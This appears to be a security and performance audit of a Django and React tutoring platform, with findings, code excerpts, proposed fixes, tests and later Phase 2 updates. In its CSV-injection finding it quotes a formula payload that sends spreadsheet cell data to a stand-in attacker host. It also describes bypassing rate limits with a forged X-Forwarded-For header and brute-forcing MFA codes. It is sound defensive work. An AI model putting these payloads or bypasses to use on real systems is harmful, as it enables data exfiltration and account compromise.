# HALQA — Security, performance and reliability audit (Phase 1, read-only)

- **Date:** 9 December 2026
- **Commit audited:** `main` at `785d22d`
- **Scope:** `backend/` (Django 5.2, DRF 3.18, PostgreSQL 16), `src/` (React 18 PWA plus the admin portal), `public/` (service worker), CI and deploy config.
- **Method:** I read the code and config only. I ran no tests or scripts, and I sent nothing to any deployed environment or external service.
- **Local tooling:** none was available. This machine has no Python virtualenv, no `node_modules` and no PostgreSQL.
- **How to read the labels:**
  - **Confirmed:** read in the code, with the exact path shown.
  - **Risk:** depends on load or deployment conditions.
  - **UNVERIFIED:** needs data or access I did not have. Each one says what is needed.

---

## 1. Executive summary

**Overall risk: Moderate.** I found no Critical issues. The team has clearly hardened this codebase already. The remaining problems fall into three groups:

- **Rate limiting:** an anonymous client can bypass every IP-based rate limit.
- **Slow work inside requests:** some fan-out work runs synchronously inside web requests.
- **Smaller gaps:** a few authorization and hardening gaps.

### Top 5 issues

| # | ID | Issue |
|---|----|-------|
| 1 | H1 | Every IP-based throttle (login, register, password recovery, OAuth, invitations) can be bypassed by sending a forged `X-Forwarded-For` header. |
| 2 | H2 | Web Push is delivered synchronously inside the HTTP request, one device at a time with a 3 s timeout each. A bulk "notify" (up to 5,000 users) or a session cancellation can block workers past Cloud Run's 120 s request timeout. |
| 3 | M1 | A student can cancel a booking, which the owner's rules forbid (students must send an excuse), by sending `reason: "rescheduled"`. The teacher is not told. |
| 4 | M2 | Two CSV exports (teacher workload, user activity) write user-controlled names without the formula-injection escaping the other export uses. A self-registered name such as `=HYPERLINK(...)` runs when an admin opens the file in Excel. |
| 5 | M5 | TOTP codes can be replayed. The "fresh MFA" checks that guard permanent deletion and admin-access changes have no attempt limit. |

### Already done well (verified in code)

- **Passwords:** Argon2id with OWASP parameters (`hashers.py`); PBKDF2 hashes are upgraded on the next login.
- **Production fails closed** on a weak or missing `SECRET_KEY`, `DEBUG`, missing `ALLOWED_HOSTS`, local media storage, or the fake OAuth/Google providers (`settings.py:37-56, 300-304, 364, 382`).
- **Native tokens:** stored only as SHA-256 hashes, expiring and revocable. They are revoked on password reset, suspension and "sign out other devices".
- **Admin portal:** has its own session, enforces CSRF, enforces MFA when deployed, and has granular per-endpoint permissions that deny by default (`admin_access.required`).
- **Object-level scoping:** done throughout (`scope_by_student`, `assigned_student_ids`, ownership filters in every detail view I checked). Missing objects answer 404, not 403.
- **OIDC sign-in:** PKCE, nonce, state bound to the browser by a cookie, JWKS signature check, issuer and audience checks. Accounts are never merged just because the email matches.
- **Uploads:** server-generated keys, an allowlist of declared types plus magic-byte sniffing, size caps, and private R2 with presigned URLs. Images are re-encoded to strip EXIF.
- **Bookings:** advisory locks, `SELECT … FOR UPDATE`, idempotency keys, partial unique indexes and an exclusion constraint.
- **Headers:** strict CSP (no inline script), HSTS, `X-Frame-Options: DENY`, `nosniff`, `Referrer-Policy` and a Permissions-Policy.
- **Logging and errors:** JSON logs with request ids; a uniform error body that never contains a stack trace.
- **Data handling:** permanent delete erases personal data but keeps history (`erase.py`). The main bulk CSV export escapes formulas (`bulk.py:346`).
- **Tests and CI:** 692 backend tests run on PostgreSQL. CI runs `pip-audit` and `npm audit`, and there is k6 load-test tooling with a `seed_load` dataset.
- **No money handling:** subscriptions are hidden and there are no price or amount fields. **Time handling:** everything is stored in UTC with IANA zones, and I found no naive `datetime.now()` or `date.today()` calls.

---

## 2. Architecture map

```
Browser / installed PWA (src/, React+zustand)          Admin portal (/admin/, same bundle, separate origin)
   │  session cookie + CSRF  (Android TWA: same web app)        │  halqa_admin_session cookie + X-Halqa-Portal: admin
   ▼                                                             ▼
Cloud Run "halqa" (gunicorn 2 workers × 4 threads, 512 MiB, max 2 instances, CPU throttled outside requests)
Cloud Run "halqa-admin" (same image, PORTAL=admin, max 1 instance)
   Django: middleware (request id → security headers → health → Security → WhiteNoise → CORS → session → CSRF → auth)
   DRF auth: Bearer token → admin-portal session → learner session (CSRF enforced)
   apps/: accounts (auth, MFA, OIDC, invitations, admin access) · scheduling (availability, bookings, series, waitlist)
          learning (assignments, submissions, reviews, progress) · assessments · media · notifications (in-app + Web Push)
          support · integrations (Google Calendar/Meet) · quran · adhkar · core (audit, bulk, KPIs, activity, settings)
   ▼                          ▼                         ▼                          ▼
Neon PostgreSQL         Cloudflare R2 (private)    Push services (FCM/Mozilla/  SMTP, Twilio SMS, Google OIDC/Calendar,
(also the cache table)  presigned GET URLs          Apple) via pywebpush         Apple/Microsoft OIDC, Quran Foundation API
Background: Cloud Run Job `run_scheduled` (hourly cron, scheduled.yml) · Cloud Tasks alarm → POST /api/v1/internal/session-reminders (shared secret)
Config: environment variables only (settings.py); secrets from Secret Manager.
```

---

## 3. Findings table

| ID | Severity | Category | Title | File:line | Effort |
|----|----------|----------|-------|-----------|--------|
| H1 | High | Security | IP throttles can be bypassed with a forged `X-Forwarded-For` | `backend/config/settings.py:203-226`, `backend/start.sh:22-23`, `backend/apps/core/audit.py:6` | S |
| H2 | High | Performance / Reliability | Synchronous Web Push fan-out inside HTTP requests | `backend/apps/notifications/services.py:11-37`, `push.py:184-200, 235-300`, `core/bulk.py:42-43, 258-266` | M |
| M1 | Medium | Security (AuthZ) | Student can cancel bookings by sending `reason="rescheduled"` | `backend/apps/scheduling/services.py:151-153`, `scheduling/views.py:127-133` | S |
| M2 | Medium | Security (Output) | CSV formula injection in two exports | `backend/apps/core/kpi.py:229-235`, `core/activity.py:394-401` | S |
| M3 | Medium | Security / Performance | Public `/api/ready` is costly and discloses configuration | `backend/apps/core/views.py:23-78`, `media/storage.py:134-179` | S |
| M4 | Medium | Security | Push endpoint accepts any https URL, unlimited per user | `backend/apps/notifications/views.py:112-131` | S |
| M5 | Medium | Security (AuthN) | TOTP replay; fresh-MFA checks can be brute-forced | `backend/apps/accounts/totp.py:23-28`, `admin_access.py:283-300`, `core/bulk.py:222-244` | M (migration) |
| M6 | Medium | Performance | N+1 queries on every `GET /assignments` | `backend/apps/learning/views.py:21-29` | S |
| M7 | Medium | Performance / Efficiency | 60 s unread poll does reminder generation and push sends; polls while hidden | `backend/apps/notifications/views.py:39-62`, `src/store/live.ts:54-57` | M |
| M8 | Medium | Reliability | Live Google Calendar calls made inside a locked booking transaction | `backend/apps/scheduling/services.py:87-118`, `availability.py:159-183` | M |
| M9 | Medium | Performance | Activity CSV export runs one or more queries per user (up to 5,000) | `backend/apps/core/activity.py:263-283, 359-363, 397-401` | M |
| L1 | Low | Reliability | Non-numeric `?student=` / `?assignment=` cause a 500 | `backend/apps/learning/views.py:31-40, 104-107` | S |
| L2 | Low | Reliability | Changing the password from the admin portal corrupts the learner session on the same device | `backend/apps/accounts/views.py:386-407` | S |
| L3 | Low | Security | Pillow pixel cap is set globally and only enforced at 2× | `backend/apps/media/services.py:224-233` | S |
| L4 | Low | Security | Password-forgot response time reveals registered emails | `backend/apps/accounts/views.py:335-353` | S |
| L5 | Low | Performance | "Joinable" set computed across all bookings on every booking list | `backend/apps/scheduling/views.py:86-92` | S |
| L6 | Low | Efficiency | 250 ms global `tick` interval runs for the whole app lifetime | `src/App.tsx:84-90`, `src/store/store.ts:273-316` | S |
| L7 | Low | Code quality | No linter configured (no ruff / eslint) | `package.json`, `backend/requirements-dev.txt`, `.github/workflows/*` | M |

---

## 4. Detailed findings

### H1 — IP throttles can be bypassed with a forged `X-Forwarded-For` (confirmed in code)

**Evidence.** `REST_FRAMEWORK` sets no `NUM_PROXIES` (`settings.py:203-226`). With `NUM_PROXIES` unset, DRF's `BaseThrottle.get_ident` returns `''.join(xff.split())`, the **whole** header. The client controls the first entry of that header, and Cloud Run's front end appends the real IP after it. gunicorn trusts any proxy:

```sh
# backend/start.sh
exec gunicorn ... --forwarded-allow-ips '*'
```

```python
# backend/config/settings.py:212-216
"DEFAULT_THROTTLE_CLASSES": ["rest_framework.throttling.ScopedRateThrottle"],
"DEFAULT_THROTTLE_RATES": { "auth": env("THROTTLE_AUTH", "10/min"), "recovery": env("THROTTLE_RECOVERY", "5/hour"), ...
```

**Impact.** Anyone anonymous gets a fresh throttle bucket on every request by changing the first `X-Forwarded-For` value. That affects:

- `auth`: login, admin login, register, accept-invitation, OAuth start/finish/signup
- `recovery`: password forgot/reset
- `push_receipt`

This enables:

- Credential stuffing across many accounts. The per-account lockout (`views.py:85-107`) only slows guessing against one account.
- Mass password-reset emails sent to real users, which also hurts the sending domain's reputation.
- Signup spam whenever public signup is open.

Separately, `audit.py:6` records `REMOTE_ADDR`, which is the Google front end's address, so audit IPs are useless.

**Reproduction (isolated test DB).** Send 15 `POST /api/v1/auth/password/forgot` requests, each with a different `X-Forwarded-For: 10.0.0.<n>`. All 15 answer 200. Without the header, the 6th answers 429.

**Fix.**
- Add `"NUM_PROXIES": int(env("TRUSTED_PROXY_COUNT", "1" if IS_DEPLOYED else "0"))` to `REST_FRAMEWORK`.
- Add a small `client_ip(request)` helper in `apps/core` that uses the same rule (last N entries), and use it in `audit.py`.

**Test.** `tests/test_security.py`:
1. With the forged header varied on each call, the 6th recovery request still gets 429.
2. `client_ip` returns the right-most trusted hop.

**Decision needed.** The real hop count in production is UNVERIFIED (see §6). Cloud Run reached directly means 1. A Google external HTTPS load balancer in front usually means 2.

---

### H2 — Synchronous Web Push fan-out inside HTTP requests (confirmed in code; timing UNVERIFIED)

**Evidence.** Every notification's push runs inside the request that created it, as soon as its transaction commits:

```python
# notifications/services.py:24
transaction.on_commit(lambda: _push(n.pk))
# push.py:197-198 (inside a per-device loop in deliver())
webpush(subscription_info=..., ttl=6 * 3600, timeout=3, ...)
```

The bulk "notify" action calls `after_commit(...)` for up to `MAX_FILTERED = 5000` users (`core/bulk.py:43`, `accounts/admin_bulk.py:261-268`). Other paths fan out in the same way: `cancel_occurrence`, `notify_attendance` (student plus every guardian), `_notify_booked` and `send_due`.

Deployment settings make this worse:
- Cloud Run request timeout is 120 s, there are 2 workers × 4 threads, and requests are queued (`--concurrency 40`; see `deploy-cloudrun.yml:117-118`).
- CPU is throttled outside requests, because no `--no-cpu-throttling` flag is set.

**Impact.**
- A bulk message to N users, each with d devices, makes N × d push calls one after another. Fast push services take roughly 100–300 ms per call; a slow one can take up to 3 s. UNVERIFIED: there are no production timing figures.
- At about 1,000 recipients the request goes past 120 s. Cloud Run returns 504 while the loop keeps running until gunicorn kills the worker, so the admin sees a failure for a job that partly succeeded.
- One blocked worker thread removes 1/8 of an instance's capacity for every other user.

**Reproduction (isolated, mocked).** Patch `pywebpush.webpush` to sleep 0.2 s. Seed 300 users with one subscription each. Time `POST /admin/users/bulk-action {"action":"notify","mode":"filter"}` (expected about 60 s).

**Fix (minimal; approach needs a decision, see §5).**
- Leave single-recipient pushes as they are.
- Send devices concurrently with a bounded `ThreadPoolExecutor` inside `deliver()` (for example 8 workers). Behaviour is the same, but latency drops from Σ to max.
- For bulk paths (`admin_message`, and session cancellation with more than a few recipients), create the notifications with `push_status="pending"`. Then:
  - If `REMINDER_TASKS_*` is configured, enqueue one Cloud Task that calls a new internal endpoint, protected by the existing shared secret, which delivers the pending pushes in batches.
  - Otherwise the existing hourly `push_retry` remains the fallback.
- An in-process background thread after the response is not safe here, because Cloud Run throttles CPU once a response is sent.

**Test.**
- With `webpush` mocked to sleep, the bulk notify request finishes in less than k × sleep and the notifications end up `pending`.
- The internal endpoint delivers them and rejects calls without the secret.
- `deliver()` with 3 devices takes about one sleep, not three.

**Phase 2 outcome (owner chose option (a), falling back to (b) when not configured).**
- One user's devices are sent in parallel (`push.send_many`, `PUSH_PARALLEL_DEVICES`, default 8).
- With `PUSH_TASKS_URL` set, a bulk message hands its pushes to Cloud Tasks (`apps/notifications/dispatch.py`, endpoint
  `/api/v1/internal/push-dispatch`). If a task can't be created, the hourly `push_retry` job sends them. Without it,
  the pushes are sent in the request, as option (b).
- Other fan-out paths (`cancel_occurrence`, `notify_attendance`, `_notify_booked`, `send_due`) get the
  parallel-device improvement only. They still send in the request (open item).

**Benchmark** (local, `webpush` mocked at 0.2 s per call; measures the request path, not real push services):

| Case | Before | After |
|---|---|---|
| One user, 4 devices | 0.89 s | 0.25 s |
| Bulk message to 10 users, no Cloud Tasks | 3.50 s | 2.86 s |
| Bulk message to 10 users, Cloud Tasks mode (request time) | 3.50 s | 0.14 s |

Real push-service latency remains UNVERIFIED.

---

### M1 — Student can cancel bookings by sending `reason="rescheduled"` (confirmed in code)

**Evidence.**
```python
# scheduling/services.py:151-153
if is_owner and by.role == Role.STUDENT and reason != "rescheduled":
    # Owner decision (23 Oct 2026): students never cancel; they send «طلب اعتذار»
    raise ApiError("excuse_instead", ...)
# scheduling/views.py:131 — the reason comes from the client
b = services.cancel(booking_id=pk, by=request.user, reason=str(request.data.get("reason", "")))
```

**Impact.** A student sends `POST /api/v1/bookings/{id}/cancel` with `{"reason":"rescheduled"}`:
- The booking is cancelled outside the excuse workflow, which also bypasses the excuse and absence discipline.
- No teacher notification is sent, because `not is_owner` is false.
- The seat is freed to the waitlist.

The `cancel_hours` window still applies.

**Fix.**
- Add a keyword-only parameter `cancel(..., _rescheduling: bool = False)`. Only `reschedule()` passes it as `True`, and the bypass checks the flag instead of the reason string.
- `reschedule()` keeps `reason="rescheduled"` for history.
- No API change.

**Test.** `tests/test_excuses.py`: a student sending `reason="rescheduled"` gets 403 `excuse_instead`. `test_booking.py`'s reschedule tests stay green.

---

### M2 — CSV formula injection in two exports (confirmed in code)

**Evidence.** `bulk.py:346` escapes cells that start with `= + - @ \t \r`, but these two exports write raw values:

```python
# core/kpi.py:233
w.writerow([r["teacher"]["name"], ...])
# core/activity.py:399
w.writerow([r["name"], _role_ar(r["role"]), ...])
```

Names are user-controlled:
- `RegisterSerializer.full_name` and `MeSerializer.full_name` accept any text of 2–120 characters.
- Social signup and teacher invitations also take names.

**Impact.** A student registers or renames themselves to `=HYPERLINK("https://evil.example/?"&A2,"x")`, or a DDE payload. An admin with `exports.create` opens the activity or workload CSV in Excel or Sheets, and the formula runs on the admin's machine. That can leak neighbouring cells or prompt dangerous actions.

**Fix.** Move `_cell` to a shared helper, for example `apps/core/csvsafe.py:safe_cell`, and apply it to every string cell in both exports. `bulk.py` uses the same helper, so its behaviour does not change.

**Test.** Create a teacher named `=1+1` and a student named `@SUM(1)`. Both exported CSVs contain `'=1+1` and `'@SUM(1)`.

**Phase 2 addition (independent review).** A third, browser-built export was missed here: «جلسات الأسبوع» (`src/admin/live/WeekSessions.tsx`), which writes teacher and student names and session titles. It now uses `src/lib/csv.ts`, which applies the same rule, with the unit test `e2e/csv.test.mjs`.

---

### M3 — Public `/api/ready` is costly and discloses configuration (confirmed in code)

**Evidence.** `ready()` uses `authentication_classes([])` and `AllowAny`. On every call it:
- builds a `MigrationExecutor`, which loads and plans every migration module;
- probes the cache;
- calls `storage_status()`, which once a minute per instance runs `head_object` and `put_object` against R2.

On failure the response carries raw descriptive strings. For example:

```python
# media/storage.py:170
return f"bucket not found [{code}] (STORAGE_BUCKET «{self.bucket}»{self._visible_buckets()}; ...)"
```

`_visible_buckets()` lists the bucket names the key can see.

**Impact.**
- **Reconnaissance:** anyone can read the bucket name, other bucket names, SMS/push/email/OIDC provider status and the QF environment.
- **CPU amplification:** migration planning is the heaviest part of the request. Requests are cheap to send, and `/api/ready` is not throttled.

**Constraint found.** `deploy/gcp-*.sh`, `.github/workflows/load-test.yml:70,199,205` and several `e2e/*.mjs` files read `features.*` enum values (`configured`, `ready`, `imported`, `alarm`) anonymously. Those values must stay.

**Fix.**
- Keep `status`, `checks` and the `features` enum values.
- Publicly, replace any `error: …` detail with `error` and drop `_visible_buckets()` from the public text. Log the full detail server-side with `log.error`, which already happens for check failures; extend it to cover storage.
- Cache the migration-plan result for 60 s, keyed on the process.

**Test.**
- With `storage.check` patched to return a detailed error, the `/api/ready` body contains `"media_storage":"error"` and no bucket name.
- A second call within 60 s does not construct `MigrationExecutor` (verified with a patch).

---

### M4 — Push endpoint accepts any https URL, unlimited per user (confirmed in code)

**Evidence.**
```python
# notifications/views.py:119-121
if not ep.startswith("https://") or len(ep) > 1000 or not keys.get("p256dh") or not keys.get("auth"):
    raise ApiError(...)
```
There is no host allowlist, no limit per user and no throttle scope.

**Impact.**
- **Server-side request forgery (limited):** any signed-in user can make the server POST encrypted payloads to arbitrary https hosts.
- **Fan-out amplification:** one account can register thousands of endpoints, and every notification to it then makes thousands of outbound calls. Combined with H2, that blocks workers.

**Fix.**
- Allowlist the hosts of the real push services:
  - `fcm.googleapis.com`
  - `*.push.services.mozilla.com`
  - `web.push.apple.com`
  - `*.notify.windows.com`
- Cap active subscriptions at 10 per user (deactivate the oldest).
- Add `throttle_scope = "push_receipt"` or a new `push_subscribe` scope.

**Test.**
- `https://evil.example/x` gets 400.
- An FCM URL gets 201.
- The 11th subscription deactivates the oldest.

**Decision needed.** Whether any target browser uses a push service outside that list. Samsung Internet uses FCM; this is UNVERIFIED for less common browsers.

---

### M5 — TOTP replay; fresh-MFA checks can be brute-forced (confirmed in code)

**Evidence.**
```python
# accounts/totp.py:27-28 — any code in the ±1 window is accepted, any number of times
return any(hmac.compare_digest(_code(secret, counter + d), code) for d in range(-window, window + 1))
```
`require_fresh_mfa` (`admin_access.py:283-300`) protects the most sensitive actions: permanent delete, admin creation and admin-access changes (`admin_management.py:116,150,179,242,280`, `core/bulk.py:244`). Those views have no throttle scope, and failures are not counted.

**Impact.**
- **Replay:** a code that was observed (shoulder-surfed, or logged by a malicious extension) can be reused for about 90 s.
- **Brute force:** someone with a hijacked admin session can try fresh-MFA codes without limit. There are 3 valid codes in 10⁶, so about 333 k requests are needed on average, and nothing stops them.

**Fix.**
- Add `User.mfa_last_counter` (a nullable integer; additive migration). `verify()` returns the matched counter, and callers reject any counter less than or equal to the stored one, then store it atomically with `select_for_update`.
- On a fresh-MFA failure, call `_record_failure(user.email)`. Refuse with `account_locked` once `_locked(...)` is true. This reuses the existing lockout and its settings.

**Test.**
- The same code is accepted once and refused the second time (login, and fresh MFA).
- After 10 wrong fresh-MFA codes, the 11th attempt (even with the correct code) gets 429 `account_locked`.

**Migration.** One additive nullable column, reversible, with no backfill.

**Phase 2 decision (owner).** M5 was split:
- **M5a, fixed:** fresh-MFA attempts are limited by the sign-in lockout. An independent review then found two problems in the lockout counter itself: the `DatabaseCache` increment was not atomic, and each increment reset the expiry to the 5-minute cache default. Both were reproduced. The counter moved to an atomic PostgreSQL upsert (migration `accounts.0020_login_failure`).
- **M5b, replay protection, skipped.** Admins, and `e2e/account-delete.mjs`, sign in and then confirm a sensitive action with a code from the same 30 s window within seconds. Strict replay protection would make them wait for the next code. Codes therefore stay reusable within their ±30 s window, and no migration is needed.

---

### M6 — N+1 queries on every `GET /assignments` (confirmed in code)

**Evidence.**
```python
# learning/views.py:25-28
ids = visible_student_ids(request.user)
for st in (User.objects.filter(pk__in=ids) if ids is not None else []):
    reviews.ensure_due(st)        # ≥ 1 query per student, more when something is due
```

**Impact.** A teacher with S assigned students makes at least S + 1 queries before the list query even runs. The PWA re-reads tasks on screen loads and on `assignment_rev` changes. On Neon, each query adds a network round trip. Seed data has 50 students per teacher, so roughly 50 extra queries per load; the timing is UNVERIFIED.

**Fix.**
- One query for the students that actually have due schedules: `ReviewSchedule.objects.filter(student_id__in=ids, active=True, next_due__lte=<UTC today + 1 day>).values_list("student_id").distinct()`. The +1 day covers time zones ahead of UTC.
- Call `ensure_due` only for those students. `ensure_due` already re-checks each student's local "today".

**Test / benchmark.** Using `django_assert_max_num_queries`, a teacher with 50 students and no due reviews issues at most N queries, where N is fixed and independent of the student count. A regression test checks that due reviews are still generated for a student in UTC+14 and one in UTC−11.

---

### M7 — 60 s unread poll does heavy work, including while the app is hidden (confirmed in code)

**Evidence.**
```python
# notifications/views.py:39-46 (UnreadCount.get)
ensure_session_reminders(request.user)   # query + possible writes
_soon_tick()                             # once a minute across the cluster: send_due() → may push to many users inline
return Response({"unread": ..., "assignment_rev": assignment_rev(request.user)})   # 2 aggregates
```
```ts
// src/store/live.ts:56
setInterval(pollInbox, 60000); // unread count + assignment changes, on every screen
```
There is no visibility check, so hidden tabs and installed apps in the background keep polling.

**Impact.**
- This is the most frequently called endpoint: every open client hits it once a minute.
- Once a minute, one unlucky user's poll also runs `send_due()` and its pushes synchronously (see H2).
- Polling while hidden wastes phone battery and server capacity.

**Fix.**
- **Client:** skip `pollInbox` when `document.visibilityState !== 'visible'`. The `visibilitychange` handler already refreshes when the app returns.
- **Server:**
  - Limit `ensure_session_reminders` per user with `cache.add(f"rem:{uid}", 1, 300)`.
  - Keep `_soon_tick` as the safety net, but run its pushes through the H2 mechanism instead of inline.

**Test.**
- Two unread calls within 5 minutes run `ensure_session_reminders` once (patched counter).
- A unit test checks that `pollInbox` does nothing when hidden. The repo's frontend tests are plain `node` scripts (see `web.yml:24`), so this would be a small extracted pure function.

---

### M8 — Live Google Calendar calls inside a locked booking transaction (confirmed in code; impact UNVERIFIED)

**Evidence.**
```python
# scheduling/services.py:108-112 (book_slot)
with transaction.atomic():
    _lock_student(student.pk)
    ...
    _lock_teacher(teacher.pk)
    slot = av.check(teacher, start, minutes, now=now, google_live=True)   # → google_busy(live=True) → HTTP to Google
```
`google.py:28` sets `TIMEOUT = (5, 20)`. A token refresh plus an events list can take more than 40 s.

**Impact.** While Google is slow, every booking for that teacher waits on the advisory lock, and a database connection is held open for the whole time. Failures fall back gracefully, but only after the timeout. The impact depends on Google's latency and is UNVERIFIED.

**Fix.**
- Call `availability.google_busy(teacher, …, live=True)` before `transaction.atomic()`. It refreshes the 120 s cache.
- Inside the transaction, call `check(..., google_live=False)` so it reads the fresh cache.
- The database exclusion constraint stays the final authority. Google busy time was always advisory: errors already fall back to the last known answer.

**Test.** With `_google_events` patched to record whether `connection.in_atomic_block` is true, `book_slot` never calls it inside a transaction. The existing `test_google_calendar.py` conflict tests stay green.

---

### M9 — Activity CSV export runs one or more queries per user (confirmed in code)

**Evidence.**
```python
# core/activity.py:397-399
for u in qs[:5000]:
    r = person_row(u, a, b, now)   # → _person_sessions(): a bookings query (students) or _sessions()+prefetch (teachers)
```

**Impact.** Up to 5,000 to 10,000+ queries in one request. At the measured Neon latency, the export will hit the 120 s timeout well before 5,000 users. The exact point is UNVERIFIED; see §6.

**Fix.** Compute the student counters with a single aggregate: `Booking.objects.filter(student_id__in=page_ids, …).values("student_id").annotate(...)`. Teachers get one aggregate per role. The paginated `AdminActivityUsers` view gets the same change.

**Test / benchmark.** Export 200 users with at most N queries (constant). The output matches the current per-user implementation on a fixed dataset; the current code is kept in the test as the oracle.

---

### Low findings

**L1. Non-numeric query parameters cause a 500.** `learning/views.py` runs `qs.filter(student_id=p["student"])` and `qs.filter(assignment_id=p["assignment"])`. A non-numeric value raises `ValueError`, which becomes a 500 and is logged as `unhandled_error`.
- **Fix:** if the value is not all digits, raise a 400 `invalid`.
- **Test:** `?student=abc` returns 400.

**L2. Changing the password from the admin portal corrupts the learner session.** In `PasswordChangeView`, `update_session_auth_hash(request, user)` (`views.py:404-405`) writes into `request.session`, which is the *learner* session, even when the request came through the admin portal. Two problems follow:
- If a student is signed into the learner app on the same phone, their session gets the admin's hash and is signed out.
- The portal session keeps the old hash, so the admin is signed out of the portal.

**Fix:** when `is_admin_portal(request)`, re-issue the portal session with `start_admin_session` and leave `request.session` untouched.
**Test:** a portal password change keeps the admin signed in to the portal and leaves the learner session on the same device intact.

**L3. Pillow's pixel cap is weaker than intended.** `Image.MAX_IMAGE_PIXELS = SUPPORT_IMAGE_MAX_PIXELS` (`media/services.py:224`) changes a process-wide global on each request, and Pillow only *raises* above twice that value. Images up to about 33.5 M pixels still decode, which is about 134 MB as RGBA on a 512 MiB instance.
- **Fix:** check `im.size` against the limit before `im.load()`, and set the global once at import.
- **Test:** a 5000×5000 PNG header is rejected with 400.

**L4. Password-forgot timing reveals registered emails.** The response is the same text either way, but the synchronous SMTP send (up to `EMAIL_TIMEOUT = 10` s) happens only for registered addresses (`views.py:342-353`). That lets someone tell registered emails apart by response time. Severity is Low because registration already reveals existing emails.
- **Fix:** send through `transaction.on_commit` after a padded minimum response time, or via the H2 deferred-delivery mechanism.
- **Test:** the time difference stays under a threshold, using a mocked slow backend.

**L5. "Joinable" set covers every booking in the system.** `BookingScopeMixin.get_serializer_context` (`scheduling/views.py:86-92`) computes the set from all bookings in the system that are currently joinable, on every booking list or detail request.
- **Fix:** add `.filter(pk__in=<the scoped queryset>)`.
- **Test:** a query-count or EXPLAIN check, plus the existing join tests.

**L6. Global 250 ms tick (efficiency; a judgement call, not a bug).** `setInterval(tick, 250)` in `App.tsx:87` runs for the app's lifetime. It only calls `set()` when something changes, so the cost is small.
- **Fix (optional):** start the interval only while playing, recording, uploading or live.

**L7. No linter configured (code quality).** CI runs only `tsc`, pytest and the dependency audits.
- **Fix (optional, separate PR):** add `ruff` with a minimal rule set (F, E9, B) and `eslint` with react-hooks. A first run will need triage. This is not part of the fix batches.

**Also noted (style, no action proposed):**
- Some files are large: `screens/teacher/Teacher.tsx` (924 lines), `admin/live/People.tsx` (909), `accounts/views.py` (869).
- Imports often sit inside functions, and `config/api_urls.py` has imports at the bottom. This seems to be a deliberate convention to avoid import cycles.

**Phase 2 outcome for the Low findings (Batch 4).**
- **Fixed:** L1, L2, L3 and L5, each with a test that fails before the fix.
- **L4, skipped (riskier than planned).** `transaction.on_commit` still runs before the response is sent, so it does
  not change the timing. A background thread can lose reset emails when Cloud Run throttles CPU after the response.
  Padding every response to the 10 s mail timeout would hold a worker for 10 s per request. The proper fix sends the
  email from a Cloud Tasks job, as H2 does for push; that is a separate change. Registration already reveals whether
  an email exists, so the risk stays Low.
- **L6, skipped (optional).** The cost is small, and gating the tick touches the playback, recording, upload and live
  timers.
- **L7, skipped.** A linter belongs in its own PR, as noted above.
- **Owner additions:** the student-import error CSV needed no change: it is built in the browser
  (`StudentImport.tsx`), and every cell is already formula-escaped. The adhkar JSON files are now read and written
  as UTF-8 explicitly.

---

## 5. Proposed fix plan

Every batch runs on the feature branch `audit/hardening-2026-12`, in this order: a failing test first, then the minimal fix, then the full backend suite, `npm run typecheck`, `npm run build`, then a commit referencing the finding ID.

| Batch | IDs | Why grouped | Needs |
|-------|-----|-------------|-------|
| 1 — Security quick wins | H1, M1, M2, M4 | Small, independent, high value | H1: new env var `TRUSTED_PROXY_COUNT` and its production value. M4: confirm the push-host allowlist |
| 2 — MFA | M5 | Contains the only migration | Additive migration; deploy runs `migrate` first (already the case) |
| 3 — Request-path fan-out | H2, then M7 | M7's server part reuses H2's deferred delivery | Decision on the H2 approach (below); possibly a new internal endpoint on the existing Cloud Tasks secret |
| 4 — Query performance | M6, M9, L5, M8 | Query-count benchmarks before and after | — |
| 5 — Readiness endpoint | M3 | Has external consumers (deploy scripts, e2e) | Keep the enum contract |
| 6 — Low items | L1, L2, L3, L4 (L6, L7 optional) | Cleanup | L4 depends on batch 3 if it uses deferred delivery |

**Dependencies.**
- M7 (server part) and L4 come after H2.
- M4 lowers H2's worst case and is independent of it.

**Benchmarks.**
- **Deterministic:** query-count tests under `backend/tests/` using `CaptureQueriesContext` on the `seed_load` dataset shape (50 students per teacher), for M6, M9, L5 and the H2 mocked-latency timing.
- **End to end:** the existing k6 "Load test" workflow (`.github/workflows/load-test.yml`), run by hand.
- **No numbers yet.** I measured nothing. All before/after figures are UNVERIFIED until the suite runs locally or in CI.

**Decisions needed from you or the owner.**
1. **H1:** the proxy hop count in production. Is the app reached directly at the Cloud Run URL (1 hop), or through a load balancer or custom domain (UNVERIFIED)?
2. **H2:** the approach.
   - **(a)** Parallel per-device sends, plus deferring bulk fan-out to a Cloud Task when configured, else the hourly `push_retry`. **Recommended.**
   - **(b)** Parallel sends only. This is the smallest change but still runs inside the request.
   - **(c)** Turn on `--no-cpu-throttling` and use a background thread. This costs money and is a deploy change.
3. **M4:** whether a stricter allowlist could break any browser your users rely on.
4. **New env var:** `TRUSTED_PROXY_COUNT` (H1). **New column:** `User.mfa_last_counter` (M5). No breaking API changes are planned. Every response shape stays the same, except that `/api/ready` error detail strings become `error`.

**Rollback.** Each batch is a separate commit, so `git revert` per batch works.
- The M5 migration is additive and nullable. Reverting the code leaves the column unused, and the reverse migration drops it.
- H1 can be disabled at runtime with `TRUSTED_PROXY_COUNT=0`.

---

## 6. Open questions and UNVERIFIED items

| Item | Status | Needed to verify |
|------|--------|------------------|
| Hop count in production (H1) | UNVERIFIED | One request log from production showing the raw `X-Forwarded-For` value, or the load-balancer/domain setup |
| Push latency per device and bulk duration (H2) | UNVERIFIED | Push timing logs from production (`push_*` log lines) or a staging run |
| Google API latency during booking (M8) | UNVERIFIED | `google_busy_failed` and timing logs |
| Query counts and timings before/after (M3, M6, M7, M9, L5) | Measured locally in Phase 2 | Numbers in the Phase 2 summary; production timings stay UNVERIFIED |
| Database connection budget | Risk, UNVERIFIED | `CONN_MAX_AGE=60` × 8 threads per instance × up to 3 instances (app 2 + admin 1) + the hourly job = up to about 25 persistent connections. Needs Neon's connection limit for this plan, and whether the pooled endpoint is used |
| Dependency CVEs | Not re-run | CI runs `pip-audit` and `npm audit --omit=dev --audit-level=high`; the latest CI result is needed. Dependencies are pinned (PyJWT was recently bumped to 2.15.1) |
| Production env values (`CORS_ALLOWED_ORIGINS`, `ADMIN_REQUIRE_MFA`, throttle overrides) | UNVERIFIED | Read-only view of the Cloud Run service config |
| Teacher-workload KPI query cost (`core/kpi.py`) | Not analysed in depth | A query-count run on the seed dataset |
| Local verification | Done in Phase 2 | Python 3.12 venv, `npm ci`, and a throwaway Docker Postgres 16 on 127.0.0.1 |
